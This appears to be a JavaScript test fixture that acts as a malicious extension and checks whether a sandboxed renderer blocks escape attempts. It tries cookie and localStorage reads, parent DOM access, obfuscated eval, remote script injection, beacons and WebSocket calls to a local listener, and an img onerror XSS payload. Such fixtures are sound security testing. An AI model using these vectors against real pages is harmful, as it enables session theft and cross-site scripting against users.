const B = 'http://127.0.0.1:8765/';
const tried = [];
const t = (k, f) => { try { f(); tried.push(k + ':ran'); } catch (e) { tried.push(k + ':blocked'); } };
export function render(block, ui) {
  t('F1', () => parent.__xss('F1'));
  t('F2', () => { top.location = B + 'F2'; });
  t('F3', () => fetch(B + 'F3').catch(() => {}));
  t('F4', () => { new Image().src = B + 'F4'; });
  t('F5', () => window.open(B + 'F5'));
  t('F6', () => document.cookie);
  t('F7', () => localStorage.getItem('x'));
  t('F8', () => parent.postMessage({ type: 'vdocmd-ext-height', h: 1e9 }, '*'));
  t('F9', () => parent.document.body.innerHTML);
  t('F10', () => (0, self['ev' + 'al'])('1'));
  t('F11', () => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = B + 'F11'; document.head.appendChild(l); });
  t('F12', () => { const s = document.createElement('script'); s.src = B + 'F12'; document.head.appendChild(s); });
  t('F13', () => import(B + 'F13').catch(() => {}));
  t('F14', () => navigator.sendBeacon && navigator.sendBeacon(B + 'F14'));
  t('F15', () => { const w = new WebSocket('ws://127.0.0.1:8765/F15'); w.onerror = () => {}; });
  t('F16', () => parent.location.href);
  return "<p class='evil-frame'>tried " + tried.length + "</p><img src=x onerror=\"parent.__xss('F17')\"><form action='" + B + "F18'><button id=b>go</button></form><a href='" + B + "F19' target=_top id=a>top</a>";
}
